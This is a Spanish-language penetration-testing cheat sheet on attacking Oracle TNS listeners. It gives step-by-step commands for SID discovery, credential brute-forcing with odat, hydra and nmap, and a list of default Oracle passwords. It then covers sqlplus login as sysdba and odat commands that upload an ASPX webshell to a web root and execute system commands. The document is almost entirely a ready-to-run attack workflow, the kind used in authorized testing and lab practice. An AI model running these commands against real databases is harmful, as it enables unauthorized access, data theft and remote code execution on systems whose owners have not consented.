# Oracle TNS (1521, a veces 1522-1529)

> Oracle Database escucha por el **TNS Listener** (Transparent Network Substrate) en 1521. Menos frecuente que MySQL/MSSQL, pero aparece. El flujo es: descubrir el **SID** (nombre de la instancia), adivinar credenciales, y desde ahí volcar datos o conseguir RCE.
> Qué buscamos: **SID válido**, **credenciales** (muchas por defecto), y ejecución de comandos si hay privilegios.

## 🧭 Ruta rápida

1. Descubre el **SID** (`odat sidguesser` / `oracle-sid-brute`).
2. **Fuerza bruta de credenciales** contra ese SID (muchas por defecto: `system/manager`, `scott/tiger`).
3. Conecta con `sqlplus` y enumera.
4. Con cuenta privilegiada (`sysdba`) → **escritura de ficheros / RCE** con `odat`.
- **Deja Oracle y pasa al siguiente si:** no hay SID ni credenciales.

---

## 1. Detección y versión

```bash
nmap -p1521 -sV $IP
nmap -p1521 --script "oracle-tns-version,oracle-sid-brute" $IP
```

## 2. Herramienta principal: odat

`odat` (Oracle Database Attacking Tool) automatiza casi todo.

```bash
# instalar si falta: apt install odat  (o desde github)
# Descubrir SIDs
odat sidguesser -s $IP -p 1521
nmap -p1521 --script oracle-sid-brute $IP
# Fuerza bruta de credenciales contra un SID
odat passwordguesser -s $IP -p 1521 -d <SID> --accounts-file /usr/share/odat/accounts/accounts.txt
```

## 3. SID brute alternativo

```bash
# hydra contra el listener (SID)
hydra -L /usr/share/seclists/Miscellaneous/oracle_sid.txt $IP oracle-sid
```

## 4. Conexión con sqlplus

```bash
sqlplus <user>/<pass>@$IP:1521/<SID>
sqlplus <user>/<pass>@$IP:1521/<SID> as sysdba      # si es cuenta privilegiada
```

**Opciones:**

| Opción | Origen | Qué hace |
|--------|--------|----------|
| `sqlplus user/pass@host:puerto/SID` | — | conecta a una instancia por su SID |
| `as sysdba` | *SYS DBA* | inicia sesión como administrador de la BD |
| `odat sidguesser` | *SID guesser* | adivina el nombre de instancia (SID) |
| `odat passwordguesser` | — | fuerza bruta de credenciales |
Credenciales por defecto habituales: `system/manager`, `sys/change_on_install`, `scott/tiger`, `dbsnmp/dbsnmp`.

Dentro:
```sql
SELECT banner FROM v$version;
SELECT username FROM all_users;
SELECT * FROM user_role_privs;
SELECT table_name FROM all_tables;
```

## 5. Explotación con odat (datos, ficheros, RCE)

```bash
# Comprobación completa de vectores
odat all -s $IP -p 1521 -d <SID> -U <user> -P <pass>
# Subir un archivo al servidor (p. ej. webshell si hay web)
odat utlfile -s $IP -d <SID> -U <user> -P <pass> --sysdba --putFile C:\\inetpub\\wwwroot sh.aspx ./sh.aspx
# Ejecutar comandos del sistema (externaltable / dbmsscheduler)
odat externaltable -s $IP -d <SID> -U <user> -P <pass> --sysdba --exec C:\\ "whoami"
```

## 6. Qué llevarte

- [ ] SID(s) válidos.
- [ ] Credenciales (por defecto o fuerza bruta).
- [ ] ¿Cuenta con `sysdba`? → escritura de ficheros / RCE con odat.
- [ ] Datos volcados → `loot/`.
